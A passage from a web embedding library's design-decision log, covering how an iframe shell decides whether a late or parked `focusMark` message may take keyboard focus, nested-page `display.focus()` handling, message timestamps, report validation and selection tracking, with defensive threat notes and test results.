`clear` cancelled it, and it didn't expire. A marker's kept `focus()` takes the keyboard with no
gesture on Chromium and WebKit (P109, P134), and the focus guard defends only the host's text fields.
So a word parked as a card closed, landing after the person had moved on to a host's button or link,
pulled the keyboard into the page.

**Found: an unparked call has no such test.** `focusMark` read nothing of the focus when this was
written: the shell asked `settling()`, `mode.elements`, `isShown(id)` and for a marker, and
`create-host.ts` asks only that a shown mark has a marker, the React handle nothing more. So an
unparked call lands from wherever the focus is, and that is what the Esc path needs: after a card
closes the focus is on the host's `<body>`, so the frame's `document.hasFocus()` is false at exactly
the moment P134 is for.

**Decision.**

1. **Where `pendingMarker` lands, it is dropped unless `document.hasFocus()` is true**, asked in the
   anchor timer, at the landing, not when the word came: where the focus was when it was parked says
   nothing of where the person is now. Dropped is dropped: not parked again, and nothing is told.
2. **The test is on the parked path only** (P137 adds a word the frame took late: not parked says
   nothing of a word's age, and what follows held only for a calm page). It sits at the landing, not
   in `focusMark`, so an unparked call is as P134 left it. In `focusMark` it would refuse every call
   of P134's normal flow on a calm page, and Escape would stop reaching the marker. The two paths
   differ in what the word is: fresh, it is the host's word of this moment, about a focus the host
   can see on its own page; parked, it is up to a second old, and the frame can't know what happened
   on the host's page since. All the shell can ask then is whether the focus is still its own.
3. **That is the intended logic, with this consequence: no focus, no grab.** In the normal flow the
   focus is on the host's body, so a first `focusMark` that happens to park is dropped, and a host
   that sends a `show` as its card closes (P134's point 3 says many do) parks every time. Only a call
   after the focus is in the frame lands: **a host calls `focusMark` again after its own move of the
   focus into the frame** (`display.focus()`). This is the host's fallback P134's point 4 didn't need,
   and that point stands for a calm page: `focusMark` first, on its own. The word can't be parked for
   the host to know, and nothing says it was dropped, so the host reads its own page a moment later:
   the frame not `document.activeElement`, and the focus still on the body (the person hasn't moved
   on), is when to move and ask again (ADOPTING has the code). Asking again is cheap: a second word
   after a landing moves nothing, and one sent while the first waits takes its place. If the host's
   move comes while the first word waits, the first lands by itself.
4. **The kept `hasFocus`.** `Document.prototype.hasFocus`, taken before content runs beside the kept
   `focus`, and called with `callOf` (the kept `Reflect.apply`), as `marker-originals` keeps a press's
   readers, so neither a patched `hasFocus` nor a patched `Function.prototype.call` answers.

**What gets worse for a host that adds no second call.** The trade is the accuracy of "back on the
marker" against never pulling the keyboard into the page. Read against the shell's anchor timer and
Raft's `backToMark` (`focusMark` once, then after 150 ms, from `<body>` only, the frame's own
`focus()`, and no second call). A call that doesn't wait is unchanged (on a calm page: P137). A call
that waits meets the
timer, which fires 150 ms after the last change or `show`, or at its run's one-second deadline
whichever is first, so on a page still changing too, and a change after the call pushes it later:
- **Normal frame, the timer fires before the host's fallback:** dropped, since the focus is on the
  body. The fallback then gives the frame the focus and not the marker; before this decision it
  landed on the marker. This is what gets worse.
- **Normal frame, the timer fires after the fallback:** the focus is in the frame by then, and it
  lands, as before. A word parked by a `show` sent with it starts a 150 ms timer of its own, so
  against a 150 ms fallback the two are within a post of each other and either can come first.
  (Raft's marks don't change as a card closes, so there it is the page's changes that park it.)
- **Nested page that had the focus (until P136):** the page's `hasFocus` stays false after the host's move (below),
  so a call that waits is dropped whenever the timer fires, whatever parked it, where it used to land.
  A nested page that never had the focus isn't measured. Raft has no nested pages today.

**Compatibility.** No API, message or report changes. A host that only ever calls on a calm page sees
no change. A host whose first call parks stops getting the landing it got by luck: that landing was
the bug, on a page the person may have left. Its fallback is the second call. An older shell lands
as it did, and a second call there is harmless. The shell is the content server's: upgrade that. Hosts whose fallback already moves the focus into the frame (Raft: "within
150 ms if the marker didn't take it") must add the second `focusMark`, or the keyboard stops at the
frame's document and not on the marker.

**Threat.**
- A page that patches `hasFocus` to say yes gets no landing the platform's answer refuses (control
  `marker-has-focus`; `marker-late` takes the test out). A page saying no only loses its own marker.
- A page can make the true answer true: it may `focus()` its own element from anywhere but a host's
  text field (P109), and a parked word then lands. That gives it nothing: it already has the keyboard,
  and it can forge the message and focus a marker itself (P134).
- A page can make a word park, by changing its content as the word comes, and so get it dropped. It
  reads the message anyway, and can take the focus back at once: failing is fine (P134), and the
  host's fallback then asks again.
- `hasFocus` says the focus is in this document (or a frame of its own), not where. A parked word can
  still move the focus off the page's own field onto a marker. That stays inside the frame, is no
  keyboard taken from the host, and a page's own focus order is not the host's to defend (P133).
- It still doesn't expire. Nothing here bounds a word parked while the content isn't in: it is only
  held to the same test when it lands, however late.
- A fresh call lands from anywhere on the host's page, a host's button too, as in P134: it is the
  host's own word, for one moment, and calling it after the person moved on is the host's mistake.
  (This said "an unparked call", which was wrong: a busy page takes one late, with no mistake of the
  host's, and that landing took the keyboard from a person who had moved on. P137.)
  The fallback above must look before it moves. The focus guard is unchanged.

**Known gap: a nested page (#proj-workspace:#214; closed by P136, which also found the explanation
below wrong on every engine).** Measured by CI on Chromium with frames in and
out of process, WebKit and Firefox (Playwright 1.63): after a nested page had the focus and the
person moved to a host's button, `display.focus()` leaves the page's `hasFocus` false, so this
decision's fallback doesn't work there for a call that waits. The host's `activeElement` is the
frame. On Chromium and WebKit the shell's is still the page's frame, so `frame.ts`'s focus listener
doesn't pass the move on (`document.activeElement !== frame`). On Firefox the shell's isn't, so that
listener's test doesn't explain it, and why isn't known. No focus goes to the page, so nothing leaks,
and a call that doesn't wait lands (tested). This is an older path than P135, in `frame.ts`, which
this decision doesn't change; `nested.spec.ts` marks the one step `test.fail` until #214 closes.

**Tested.** Measured by CI's run of these specs, on the engines as Playwright builds them.
`leak/annotate.spec.ts`, three engines: "document.hasFocus() in a frame says where a host's moves leave the focus…" (the probe:
a host's field, the body, the host's move in, the page's field, a host's button, the move back, an
unparked landing); "a parked focusMark doesn't land once the person has moved on…" (`marker-late`),
parked by a `show` with the person already gone; "a focusMark parked with the focus in the frame…"
(`marker-late`), on a page that keeps changing, the person gone before it lands; "a parked focusMark
with the focus on the host's body is dropped; after the host's own move…" (`marker-late`), the second
parked too, and Enter on it reporting that mark; "a page that patched hasFocus…" (`marker-has-focus`, `marker-late`). P134's
"focusMark puts the focus on that mark's marker…" is the unparked call from the body, on a calm page,
unchanged; "focusMark right after a show…" now moves the focus in first. `leak/served/nested.spec.ts`:
"a parked focusMark lands on a nested page's marker while the focus is in the page…", "a focusMark that
doesn't wait lands on a nested page that had the focus…", and "a page that had the focus gets it back
by the host's own move…", the known gap, `test.fail` from that step on. `test/annotate.test.ts`: the kept function, the
landing's test, and no read of the focus in `focusMark`. CI's WebKit is Playwright's build, not
Safari; Safari and iOS are unmeasured. Playwright emulates a focused window on every engine, so
`hasFocus` false for a window behind another app (dropped, by the standard) is unmeasured too.

**Rejected.**
- The test in `focusMark`: see point 2.
- A time limit on the parked word: how long a word has waited says nothing of where the person is;
  a word 100 ms old can land on a person who moved on at 90.
- Reading the host's focus from the host: `focusMark` sent only if the frame holds the focus, or a
  host-side recheck when the frame settles. The first is the Esc path again, the second a new report
  and a round trip for a moment where failing is fine.
- `activeElement` in the frame (dropped unless on `<body>` or the layer): stricter inside the page, and
  the page writes that document; the wall here is the frame's edge.
- Parking the word and landing it when focus next comes into the frame: a word with no end, landing
  at a moment nobody asked for.

**Revisit when** a host needs a parked word to land without moving the focus in first; CI or a real
Safari shows `hasFocus` disagreeing with the host's `activeElement` after `display.focus()`; or a
word must expire by itself (a host that sends many, or content that stays out for long).

## P136 · 2026-11-06 · `display.focus()` reaches a nested page: the host's word to its shell, in a task of its own · Superseded by P149

Amends P111 and closes P135's known gap (#proj-workspace:#214). Tenny's requirement, #proj-workspace:#211:
`marker-late` covers the nested case.

**Context.** On a nested page that had the focus, `display.focus()` left the page's `hasFocus` false.
P135 explained that from snapshots and `frame.ts`: the shell's `activeElement` was still the page's
frame, so its listener didn't pass the move on; on Firefox, unexplained. Nobody had seen the listener
fire. So this measured first (CI on #112, runs 42281836768 and 42284603904, on `frame.ts` as main had
it: each frame logging its own focus events, its `focus()` and `blur()` calls, and where a key landed,
from an init script over the console, nothing evaluated in the shell or the page).

**Measured: the explanation was wrong, on every engine, and the bug is wider.**
- **Chromium (headless shell and full, frames out of process) and WebKit.** The listener fires. The
  shell's `activeElement` is `BODY` then, not the frame: focus leaving a frame clears each document's
  on the way out. So the test P135 named passes, and `frame.focus()` is called. It sets the shell's
  `activeElement` and fires the element's `focus`, and the focused frame doesn't move: no `blur` on the
  shell's window, nothing in the page, the next key at the shell. The frame in P135's snapshots was
  that failed call's effect, not its cause. From a later task the same call goes through.
- **Firefox.** From a focused element of the host's, the shell's document gets `focus` and its window
  doesn't, so the listener never runs and `frame.focus()` is never called: not refused, not asked. A
  later task's call goes through with no gesture. From the host's `<body>` both get it, and the
  listener's own call goes through inside the event: why `had-body` was fine there.
- **Not only a page that had the focus.** A page that never had it fails the same way (P135 hadn't
  measured that). And with the focus already in the page, Chromium and WebKit move it out to the
  shell: the host's move took the keyboard from the page, and the next key went nowhere. Firefox leaves
  it in the page.
- **Why inside the event, a reading not a measurement:** Chromium's and WebKit's focus controllers
  ignore a change of the focused frame while one is in progress. What is measured is the behaviour.
- **Firefox's key rule** (Gecko's `IsHandlingKeyBoardEvent`, no focus into a cross-origin frame while
  a key is handled) had nothing to do with this: there is no key in that case. It is a separate limit,
  under Residual.

**Decision.**
1. **`display.focus()` tells the shell** (`porthole/shell/focus`, no params): for a nested frame, after
   the guard's move and only if it landed (the frame is the host's `activeElement`). It is a message, so
   it runs as a task of the shell's own, outside the focus event.
2. **The shell acts on it only while the focus is on its own document** (`holds`: set by a `focus` on
   its window or, for Firefox, its document, cleared by its window's `blur`), and `document.hasFocus()`
   agrees: it blurs its frame (a failed call left it active, and `focus()` on the active element does
   nothing), then focuses it. Not holding the focus, it moves nothing, so a page that has the focus
   hears no blur from the word (the host's own call is another matter: "After its review"), and a word
   that came late takes nothing from where the host went on to.
3. **A word ahead of its focus waits 250 ms, once.** The two cross processes; a word that comes first
   is kept that long, and spent on the next focus, in a task. In the one trace read per engine the
   focus came first; this is for an order nothing promises, and it hasn't been seen to run.
4. **The listener and the focus guard stay as they were.** `focus-guard.ts` isn't touched: the host's
   move is judged as before, and handing on inside the frame leaves the host's `activeElement` on the
   frame, so the guard reads no change. Only the listener's comment changes: it spoke of a Tab, which
   doesn't land there (Residual).

**Compatibility.** An older shell drops a word in its namespace, and an older host sends none: either
way as before. The shell is the content server's: upgrade both.

**Threat.** Nothing widens: no CSP, sandbox, gate or guard rule changes.
- **Who can start it.** The shell takes the word from its parent, on a host origin, as P120's ask. A
  page's message comes from its own window, goes down the other branch and is dropped by namespace;
  said to the host's window, it is one more word the transport drops. So a focus reaches the page by
  this path only as the host's own move, which P111 and P120 already allow.
- **`comments.open`.** The guard's `earned` for a host's move is what it was, so the gate already
  passed after `display.focus()`; a page that holds the focus adds no gesture to it.
- **What a host gets.** The move does now put the keyboard in the page, which is what it was documented
  to do. Calling it after the person moved on takes the keyboard from them, as §6 says: that duty is
  the host's, and it now bites on a nested page too.
- **A stale read.** Out of process, the shell's `hasFocus` can lag the host's move on by a moment. A word
  that passes then gives the page the focus the host just asked it to have. The case the shell can see
  is held (control); this one is the width of a process hop after a host's own call.

**Rejected.**
- **Blur first, in the listener** (the first candidate): inside the event it is the failing call with a
  no-op before it, and on Firefox from a button the listener doesn't run.
- **`hasFocus` for `activeElement` in the listener** (the second): the test never was what stopped it.
- **Passing on from the listener, a task later, for any focus.** It would also fix the frame's own
  `focus()`, so the React step, with no message and no host change. But it passes on any focus into
  the shell, and a page can make one with `parent.focus()`: a new way for a page to start the shell's
  own move. Modelled in the shell, measured: on Chromium it gave the page the focus; on Firefox and
  WebKit it didn't (Firefox's window hears nothing, and `parent.focus()` moves nothing on WebKit). That
  buys a page nothing it hasn't: with no gesture, its own `field.focus()` puts the focus in the page on
  all four (Firefox: in its document, not on the field; at odds with P120's note that WebKit refuses
  one, a case not looked at again here). So this is no measured hole. It is left out because P111 and
  P120 name the host's move and not a page's, and the word is enough for what was asked. If React hosts
  of nested pages come up, this or a `focus()` on the handle is the choice to make.

**Residual.**
- **The frame's own `focus()` stops at the shell** (no word): on Chromium and WebKit from anywhere, on
  Firefox from a focused element of the host's. ADOPTING's React step is that. React has no `focus()` on
  its handle, and adding one is an API decision this doesn't take.
- **Firefox: `display.focus()` inside a key's own handler moves nothing**: the host's own `frame.focus()`
  leaves its `activeElement` where it was, so there is no move to pass on. Consistent with Gecko's rule;
  measured once on a nested page, not on others. ADOPTING's fallback runs in a timer, and isn't hit.
  `test.fail` on Firefox alone holds it.
- **Where the focus lands.** In the page's document, not on its old element: focus leaving a frame
  clears its `activeElement`, so after the move it is `<body>` on all four. WebKit puts it back on the
  field at the next key.
- **A Tab** was never the shell's: from the host's button it goes straight into the page on all four
  (measured), with no focus on the shell, so nothing here touches it.

**The control Tenny asked for.** "The person has moved on" on a nested page had none, and it wasn't
only unrun, it couldn't have failed well: the case waited a fixed 600 ms, asked only the host's
`activeElement` and the page's `hasFocus` (an engine that lands a marker inside a frame without the
host's focus would pass), and `marker-late` didn't reach a nested page at all: its edit is to
`annotate.ts`, which there is in the served shell, so it has to be in `weakenings.ts`'s `SERVED`. Now
the case is its own test, starts with no marker holding the page's focus, waits for the `anchored`
report naming the mark, and asks the page's `activeElement` first. `marker-late` runs `nested.spec.ts`
and must fail it on Chromium, WebKit and Firefox. `chromium-oopif` runs the case, but no control: the
registry's engines are those three (`controls.ts`).

**Tested.** `test/nested.test.ts`: the word, told as each engine tells it; moving nothing without the
focus; a word ahead of its focus, once, and too old; a page saying it. `leak/served/nested.spec.ts`:
"a page that had the focus gets it back by the host's own move, and a parked focusMark then lands…"
(P135's step, no `test.fail`), "a page that never had the focus…", "the host's move into a page that
holds the focus leaves it there", "the host's move from its own text field reaches the page, and the
focus guard takes nothing back", "the host's move takes no keyboard from where the host's page went on
to in the same task" (control `shell-focus-held`), "the host's move from inside a key's own handler…"
(`test.fail` on Firefox), the page saying the word in "the shell's words are the shell's alone…". The
keyboard's cases and `nested-fight` run unchanged. Static checks only where this was written: CI is
the run. CI's WebKit is Playwright's build, not Safari; Safari and iOS are unmeasured.

**After its review** (Tenny, #112). Every case began from a press, where the shell never held the
focus. If an engine's shell window got no `blur` during a handover, `holds` would stay true, `hasFocus`
would be true with the focus in its child, and a second `display.focus()` would blur and refocus the
page, which would lose its field. UX, not security; Firefox the likeliest.
- **Measured (CI on #113, run 42297050666): it doesn't happen.** After a move in from a host's button,
  with the page's field then focused by the page, a second `display.focus()` left no `blur` in the page
  and the next key in its field, on Chromium, full Chromium, WebKit and Firefox. So the shell doesn't
  change. It agrees with the traces of #112: the window's `blur` fires in the handover on all four.
- **That case is now held.** "a second host's move into a page it just handed the focus to…", and
  `shell-focus-held` has to fail it too: that the page's blurs are heard at all is what that shows.
- **A correction: a page can still hear a blur from `display.focus()`, from the host's own call.** With
  the focus in the page by the person's press, Chromium and WebKit answer the host's `frame.focus()` by
  moving the focus out to the shell: `blur` on the page's field and window, before any word (the
  `in-page` trace of run 42281836768, on `frame.ts` before the word). The word then brings it back, so
  the page has the focus again, but it heard a blur and its field is no longer its `activeElement`.
  This case differs in how the page got the focus. Why that decides it is a reading, not a measurement:
  after a host's own move the host's document already holds the frame as its focused element, so a
  second `focus()` is no move, and after a press it doesn't. No word could stop that blur, the shell
  hasn't heard of the move yet, so it would be the host's change (no `frame.focus()` for a nested frame
  that is already its `activeElement`, the word alone). Not done here: nothing asked for it, and it
  isn't known that a host calls `display.focus()` with the person already in the page. Firefox doesn't
  do this: it leaves the focus in the page.

**Revisit when** a host of nested pages uses React; a host calls `display.focus()` with the person in
the page and the blur shows; Firefox's key rule moves; or an engine lets a frame move inside the focus
event that made it the focused one (then the word can go).

## P137 · 2026-11-07 · A `focusMark` is judged by when the host sent it, not by whether it was parked; a last line comes with its scroll; a host's shortcuts are under the second focus exception · Accepted

Amends P134 and P135. From the audit of 0.14.11 to 0.14.13, #proj-workspace:#215.

**Context.** P135 asks where the focus is only of a word parked while the marks are found, and
whether a word is parked is decided as the frame takes it, not as the host sends it. A page busy with
something that changes no DOM isn't settling, so the word comes late, unparked, and lands unasked.
A frame out of process doesn't stop the host's page, so the person goes on meanwhile. If the same
page changes the DOM as it wakes, the word is parked and dropped: the page's last act decided, not
the word's age. So what P135 and §7 said of a word that doesn't wait ("the host's word of this
moment", a late landing "the host's mistake") and what 0.14.13's changelog promised ("takes no
keyboard from a person who moved on") held only on a calm page.

**Measured.** `leak/nested-late-word.spec.ts` and the new case in `served/nested.spec.ts`, against
main's shell, CI runs 42330653613 and 42331677092 (Playwright 1.63). With a real click on a host's
button 200 ms into 1 s of page work, on `chromium-oopif` the host's `activeElement` was that button
after the click, the frame once the page was done, and the marker held the frame's focus. With the
focus moved to that button in the task that sends the word, the word landed on all four projects,
a nested page's too.
The real click passes on the three in-process projects: the host's page freezes with the frame, and
the click comes after the landing. From a host's text field the focus guard takes the move back (the
audit's measure, not repeated here), so this is about buttons, links and a host's own lists.

**Decision.**

1. **`createHost` stamps the word**: `{ id, at: Date.now() }`, as it is sent.
2. **A word 100 ms old or more is held to P135's test where it comes**: dropped unless the shell's
   document has the focus. The test is the same function, through the kept `hasFocus`, so a word that
   passes lands as a parked one does, and one that doesn't is dropped and nothing is told. A word
   the shell parks is still asked at its landing, whatever its age, and only there.
3. **Below that, nothing is asked**, as P134 needs: the focus is on the host's `<body>` on a calm
   page's Esc path, so a test there would stop Escape reaching the marker. A second word after the
   host's own move (Raft's `backToMark`, 150 ms on) is fresh and lands; if the page is still busy
   it is late, the focus is in the frame by then, and it lands too.
4. **The clock.** `Date.now`, on both sides: one machine's wall clock, the only clock two realms can
   compare (`performance.now()` counts from each realm's start). The shell's is `Date.now` taken
   before content runs, called with `callOf`, as the kept `hasFocus` is. Comparing is all it does with
   the numbers, and nothing there can be patched.
5. **What counts as old.** No stamp, or one that makes no number, is old: it can't be known fresh.
   A stamp ahead of the shell's clock gets the same 100 ms: two processes can read a clock a little
   apart, and past that the clock was set back and the age says nothing. A word dropped by a clock
   that moved is a word dropped, and the fallback asks again.

**The number.** It has to clear what a calm page's word takes to arrive, and it has to end before a
host's own fallback looks, since a word landing after that look can pull back a person the host
just saw move on.
- **Measured from below.** How old a word is as a page takes it, on CI's four-core runners with the
  suite's other workers running, from the host's `Date.now()` to the page's in its `message`
  listener (a probe in run 42330653613, not kept): 8,400 words, 2,100 on each of `chromium`,
  `chromium-oopif`, `webkit` and `firefox`, on a plain frame, a nested page (two hops) and a page
  drawing to a canvas for 8 ms of every animation frame, posted from a timer and from a real
  Escape's `keydown`.

  | | median, worst round | 99th, worst round | most |
  | --- | --- | --- | --- |
  | Plain frame or nested page, from a timer | 0 to 1 ms | 1 to 3 ms | 10 ms |
  | The same, from a real Escape | 0 to 10 ms | 1 to 17 ms | 17 ms |
  | The page drawing every frame | 0 to 2 ms | 7 to 13 ms | 30 ms (WebKit) |

  No word was read ahead of its stamp, and the shell reads it before the page does.
- **From above.** Raft's fallback looks at 150 ms, ADOPTING's sample at 200.
- **So 100 ms**: over three times the worst of those 8,400, for machines slower than CI's, and clear
  of the first fallback. A person who moves on inside it isn't defended, and P135's objection stands
  (a word 100 ms old can land on a person who moved on at 90). This narrows that, it doesn't end it.
  How soon people go on after a close isn't measured, nor what these numbers are on a person's busy
  machine: 100 ms is taken as faster than a person from an Escape to a click, not shown to be.

**Compatibility.** An older shell ignores `at`, and behaves as it did. **An older host with a newer
shell loses the calm landing**: its word has no stamp, so from `<body>` it is dropped. That is the
choice in point 5. Taking no stamp as fresh would keep that landing and leave this bug for every
such host. Failing is fine here (P134), and pulling the keyboard is what P135 set out to end; a host
with P135's fallback still lands, the frame focused by then. A shell is the content server's, so
upgrade the two together. Nothing a host stores or reads changes.

**What gets worse for a host.** A word delayed past the bound with the person still on `<body>` used
to land and is now dropped: on a busy page, and, where the frame shares the host's thread (as CI's
headless shell and Firefox do, and WebKit by the click's result), when the host's own task runs on
past 100 ms after the call (a heavy render as its card closes). The host's fallback picks that up.
Hosts should call `focusMark` as their close runs. How long a real host's close takes wasn't measured.

**Threat.**
- A page that stops or replaces `Date.now` gets nothing: the kept clock is what's read (control
  `marker-clock`). A page that patches `hasFocus` gets no landing here either (`marker-has-focus`, now
  on both tests through one function).
- The word's stamp is the host's clock, and the page reads it. It tells the page how late it took the
  word, which it could tell from its own work, and the time, which it has.
- A page can forge the word with a fresh stamp, or patch `MessageEvent`'s `data` so a real word reads
  fresh (the shell reads `event.data` live, as for every word here). It then lands its own marker,
  which P134 accepts: it can `focus()` an element of its own. P137 protects the person from a page
  that is only busy, not from one that means it: `focus()` was never closed to a page, off the host's
  text fields (P109).
- A page can get a word dropped by staying busy past the bound, as P135's page can by changing its
  content. Failing is fine, and it reads the message anyway.
- A person's move inside the bound isn't caught, above. The focus guard is unchanged, and still
  all that defends a host's text field.

**Controls.** `marker-busy` takes the new test out, and must fail, by `probe:`, on Chromium, WebKit and
Firefox: "a focusMark a busy page takes late doesn't land once the host's page has moved on", its
`Date.now` and `hasFocus` cases, and the nested case. Those move the focus in the task that sends the
word, since an engine with one thread for the frames can't show a click in that wait. The real click
is its own case, for `chromium-oopif`, which no control runs (P136). `marker-clock` reads the live clock
and must fail the `Date.now` case. `marker-late` still takes out only the parked test: the landing
calls `focusMark` as not late, or that control would go blind behind the new test.

**Tested.** `test/annotate.test.ts`: the stamp; the kept clock and the handler's read; the rule itself
at its bounds and with no usable stamp (`WORD_LATE`, spliced as `MARKER_HIT` is, and run); one read of
`hasFocus`. `leak/nested-late-word.spec.ts`, in a `nested*` file so `chromium-oopif` runs it, though
its frames aren't nested: the click; the moved-on case, with a patched `Date.now` and `hasFocus`; a
late word with the focus in the frame lands; five calm closes from the `<body>` land; Raft's fallback
lands, with the first word 130 ms late. `leak/served/nested.spec.ts`: the word through the shell.
Written on a host where test runs are paused: CI is the run. CI's WebKit is Playwright's build, not
Safari; Safari and iOS are unmeasured.

**Rejected.**
- Asking `hasFocus` of every word: Escape stops reaching the marker (P135's point 2).
- The message's own `event.timeStamp`: the frame's, made after the wait this is about, and nothing of
  when the host sent it.
- `performance.timeOrigin + performance.now()` on both sides, to survive a clock set back: two more
  originals to keep, for a case where a word is only dropped.
- A time limit that drops a word (P135's rejected one): age here doesn't drop a word, it decides
  whether to ask. A parked word still doesn't expire.
- A round trip (the frame asks the host if the word still stands): a report and a wait, for a moment
  where failing is fine (P135).

### A last line comes with its scroll

The shell sends `lastLineDocumentRect` and the `scroll` it was read at together (`placeOf`, P133), and
ADOPTING's sample reads `report.scroll.x` wherever the line is set. `parseReport` checked each alone, so
a forged `selected` or `tracked` with the line and no scroll got through, and that sample threw in
the host's listener. `emit` doesn't catch a listener's throw, so the listeners after it missed that
report. A page can stop a composer opening by not reporting a selection, so that is all it gained.

**Decision.** `parseReport` drops a report with a last line and no scroll, as one malformed part drops
the whole. On `selected` the two are a strict pair. On `tracked` and `anchored` the rule goes one
way, since **the scroll alone is a shell's own**: 0.14.10's `tracked` and `anchored` have it with no
last line (P132 came a release before P133), and a newer shell's `tracked` and results have it where
`lastLineOf` finds nothing drawn. A strict pair there would have dropped those two, every report of
a 0.14.10 shell, and left a host following a mark with nothing. `anchored` wasn't in the audit: a
result's last line is read with its report's `scroll` the same way, so it has the same hole.

**Older shells, read from their tags.** 0.14.9: `selected` and `tracked` with `rect` alone. 0.14.10: the
same `selected`; `tracked` and `anchored` with `documentRect` and `scroll`. 0.14.11 on: as now. None
sends a last line without a scroll, so an honest shell of any age loses no report (`test/annotate.test.ts`).

**Compatibility.** Only a forged report goes, so a host reads what it read. Raft's `selectionPlace`
reads these two; its source wasn't in reach here, and nothing a real shell sends changes for it.

**Not done.** `documentRect` on `tracked` and on results, without `scroll`, still passes: ADOPTING tells
a host to test for `scroll` there, and its sample does.

### The second exception names keys

P134's second exception to "takes no focus" lists "every control in that view that can write". Once the
focus is on that `tabindex="-1"` container, the person's next keys go to the host's document: the
container's key handlers and the host's page-wide shortcuts, neither of them a control in that view.
Before P134 keys typed in the frame stayed in the frame. With the exception a page can forge `activated`
while the person types in its own field and move their keys to the host, and a host whose single key
writes (an `r` that resolves, Cmd+Enter that posts) could meet all three conditions as worded and still
act on keys meant for the page.

**Decision.** §6 and ADOPTING's "Key or pointer" say so: a key handler or page-wide shortcut that can
write while the focus is in that view needs the same gate. The third condition's purpose already
covered it, and its list didn't. By reading: no host with such shortcuts was built to show it. A duty
of the host's, like the rest of the exception. No code changes.

**Revisit when** a host's calm closes are seen dropped (the word's age on a real machine); people are
seen moving on inside 100 ms; a platform gives frames a clock that is shared and monotonic; or the
parked word's own age should count.

## P138 · 2026-11-08 · The selection followed: a composer stays beside what it is for, and what was picked stays lit · Accepted; amended by P140

Amends P112 (`track` follows the selection too) and P118 (`trackedSelection`). From a Raft user's
report, Kirby's design.

**Context.** A host opens its composer on `selected`, where the selection is at that moment. A pick
ends with element mode, and its outline with it (`hover = null`), so after the click nothing in the
page says which element the composer is for. `selected` is sent once for a pick, and for words again
only once a scroll settles, at most a second apart (P105). So a composer drawn as a popover at the
report's box stays where the element was as the page scrolls, resizes or lays itself out again, and
covers whatever comes there. A posted comment's card has what the composer lacks: `track(id)` follows
its mark at every animation frame (P112), with its place in the document (P132), and `anchored` says
when it is orphaned. But it follows a mark by id, and the selection has none.

**Decision.**

1. **`annotations.track({ selection: true })`** follows the selection the frame last reported as
   `selected` (the element picked, by a click or a held block, or the words selected) instead of a
   mark. One followed thing at a time, as before: a mark's id, `null` or `clear` ends it; a `show`, a
   `stop` and a pick's end leave it. It is kept for a frame that runs later, as a followed mark is.
   On the wire it is `porthole/annotate.track` with `{ id: null, selection: true }`.
2. **The shell keeps what each `selected` reported**: the element, or a copy of the range (the DOM's
   own `cloneRange`, taken before content runs), which the page's changes keep up to date and which
   outlives the page's own selection (a click elsewhere, the host's `clearSelection`, P115). A newer
   `selected` replaces it, and a followed selection follows the new one from the next frame. Taken
   out of the page (a re-render), it is found again by its anchor, as a mark is, at most twice a
   second while it is gone.
3. **`porthole/annotate.selectionTracked`** reports it as `tracked` reports a mark, on the same clock
   (an animation frame where it moved, at most one every 16 ms), and also when the frame's viewport
   changed size: `{ state: "attached", rect, documentRect, lastLineDocumentRect?, scroll, inView }`,
   or `{ state: "orphaned" }` once while it isn't in the page (or the frame has nothing to follow, a
   new frame after a reload). The first comes at the frame after the host asks. `inView` is whether
   any of its box is inside the viewport. It is a new method, not `tracked` with another shape, so
   that `tracked`'s `id: string` stays as hosts read it and an older host drops it unread (an unknown
   method is no report, and not a malformed one).
4. **`createHost` takes it only while it follows the selection**, at most 60 a second together with
   `tracked` (one array: one followed thing, one rate), outside the bridge's rate as `tracked` is
   (P112). Its `rect` is clamped (P104); `documentRect` and `lastLineDocumentRect` are checked and
   left unclamped (P132, P133); `inView` is the page's word and the host's together: false unless
   its box as reported reaches the viewport as the host reads it (`inViewport`), so a page can't say
   "in view" of a box the clamp puts on an edge. Every field but the last line is required: the
   method is new with its shell, which always has them.
5. **The followed selection is drawn** in the shell's layer while it is followed: an element in the
   picking outline (blue, lighter, without the tag that names it), words with a light blue fill and
   a line under them, apart from the marks' yellow, since no comment is there yet. In the layer's
   `aria-hidden` outlines, under the layer's `pointer-events: none`: no pointer, no Tab stop, no
   name. It goes when the following ends.
6. **React**: `trackedSelection?: boolean`. While true the selection is followed in
   `trackedAnnotation`'s place; false gives that mark back. A separate prop, not a wider
   `trackedAnnotation`, so the composer's state and the open card's are each a host's own value and
   the precedence is Porthole's, once.

**How a host tells, and what an older shell does.** A shell that follows a selection answers at its
next animation frame, `attached` or `orphaned`. An older shell reads `{ id: null, selection: true }`
as `track(null)`: it follows nothing, sends nothing, and draws nothing, which is today's behaviour,
and a host that places by `selected`'s boxes until a `selectionTracked` comes keeps it there. An
older host never asks, so a newer shell never sends it; a page that sends it anyway to an older host
sends a method that host doesn't know.

**Not a loosening.** No CSP, sandbox flag, egress, gate or allowlist changes, and no new budget:
- *Frame to host.* The same boxes the frame already sends in `selected` and `tracked` (`rect`,
  `documentRect`, `lastLineDocumentRect`, `scroll`) and a boolean, through the same checks, the same
  clamp and the same 60 a second as `tracked`, which it shares, since one thing is followed at a
  time: a host that followed a card and now follows a composer takes what it took. No anchor, label
  or words go with it: those went with `selected`. The host takes it only after it asked.
- *Host to frame.* The page reads the host's messages (it shares the shell's realm, P053). It learns
  that the host follows its selection, and when that ends: that a composer is open on it, and closed.
  That is P112's `track(id)` (which card is open) and P121's `clearSelection` (when the person was done)
  for the composer: end it on every close, posted or dismissed, so the end says nothing of what came
  of it, as P121 asks of the clear.
- *What the page can do with it.* It moves the host's composer, within its frame, as often as 60
  times a second, and can say it is out of view or gone. P112 accepted that for a card that follows
  its mark, under THREAT_MODEL §6's guard of a view a report moves (no press for 500 ms after it
  appears or moves, beside the frame where it can, no focus but by §6's exceptions); a composer that
  follows is such a view, and a composer hidden for `inView: false` and shown again appears again.
  `selectionTracked` joins §6's list. A forged `orphaned` or `inView: false` is no more than a page
  that never reports a selection, which it can already do; a host keeps the person's words in the
  composer either way.
- *The layer.* A closed shadow root the page can't read, as for marks; the highlight takes no
  pointer, so the page's clicks and selections reach it as before.

**Focus and keys.** Following reads boxes and draws; it calls no `focus()`, changes no selection,
adds no listener, and prevents and stops no event. Markers' tab stops, `focusMark` and its tests
(P134, P135, P137), `display.focus()` on a nested page (P136), the hold gesture (P112) and Escape (a
pick's, and text mode's `cancelled`) are as they were. Escape in the frame doesn't end the following:
the host ends it from its composer's own Escape, and a frame's Escape while text is selected is
`cancelled` as before (P112).

**Rejected.**
- *A draft mark for the composer* (`show` with `kind: "draft"` and `track` its id), which works today:
  a draft is a comment the author kept, drawn with a marker, a button in the page's Tab order and
  named "Draft comment" (P107, P133), anchored again from its selectors (best-effort, 150 ms after a
